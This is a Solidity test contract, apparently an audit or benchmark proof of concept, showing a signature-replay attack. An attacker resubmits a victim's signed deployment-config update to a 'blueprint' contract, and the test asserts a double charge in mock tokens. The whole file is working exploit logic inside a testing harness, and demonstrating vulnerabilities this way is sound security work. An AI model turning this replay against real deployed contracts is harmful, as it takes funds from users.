// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "./MockERC20.sol";

contract Exploit_11_L04_r1 is ExhibitHarness {
    uint256 constant COST = 100e18;
    bytes32 constant PROJ = keccak256("replay-project");
    string constant CONFIG = "updatedConfig";
    string constant SERVER = "app.crestal.network";

    address user;
    address attacker;
    bytes32 reqID;

    function _setup() private {
        // Admin configures payment token and update cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        // Victim funds and approves the protocol for normal fee payment
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates a deployment request (status Issued, owner = user)
        vm.prank(user);
        reqID = blueprint.createAgentWithToken(
            PROJ, "proposal", address(0), "server", address(mockToken)
        );

        // A worker picks up the request so status becomes Pickup
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(PROJ, reqID);
    }

    function exploit() internal override {
        user = vm.addr(0xA11CE);
        attacker = vm.addr(0xB0B);

        _victim(user);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();

        uint256 balBefore = mockToken.balanceOf(user);

        // Victim signs the update digest
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJ, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Legitimate first use by victim
        vm.prank(user);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PROJ, reqID, CONFIG, sig
        );

        // Attacker replays the exact same signature and parameters
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PROJ, reqID, CONFIG, sig
        );

        uint256 balAfter = mockToken.balanceOf(user);
        assertEq(balBefore - balAfter, 2 * COST, "signature replay did not double-charge victim");
    }
}
